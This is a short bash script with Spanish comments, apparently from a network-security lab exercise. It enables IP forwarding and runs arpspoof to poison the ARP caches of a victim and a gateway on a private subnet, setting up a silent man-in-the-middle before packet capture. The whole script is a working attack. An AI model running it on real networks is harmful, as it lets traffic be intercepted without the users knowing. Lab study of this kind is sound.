#!/usr/bin/env bash
# =============================================================================
# 04 - ARP spoofing entre victima y gateway
# MAQUINA : parrot
# ORDEN   : tercero del Ej.2, antes de capturar.
# RESULT  : la victima asocia 10.10.10.1 a la MAC del atacante
# =============================================================================
# Por que arpspoof y no bettercap: bettercap no detectaba el gateway porque
# Parrot no tiene ruta por defecto por enp0s8 (sale por su NAT). arpspoof
# recibe las IPs explicitas y no depende de la tabla de rutas. Ese fue el
# diagnostico del "could not find spoof targets".
set -uo pipefail
export PATH="$PATH:/usr/sbin:/sbin"

VICTIM=10.10.10.20
GATEWAY=10.10.10.1

# ip_forward: sin esto el atacante corta la conexion y el usuario lo nota.
# Un MITM silencioso REENVIA el trafico.
sudo sysctl -w net.ipv4.ip_forward=1

echo "MAC del atacante (debe coincidir con la que vea la victima):"
ip link show enp0s8 | grep ether

# arpspoof:
#   -i enp0s8          interfaz del segmento
#   -t 10.10.10.20     victima
#   -r                 envenenar en ambos sentidos (tambien el gateway)
#   ultimo argumento   IP que se suplanta (el gateway)
# Al salir con Ctrl+C, arpspoof RESTAURA las tablas: eso tambien es evidencia.
sudo arpspoof -i enp0s8 -t "$VICTIM" -r "$GATEWAY"
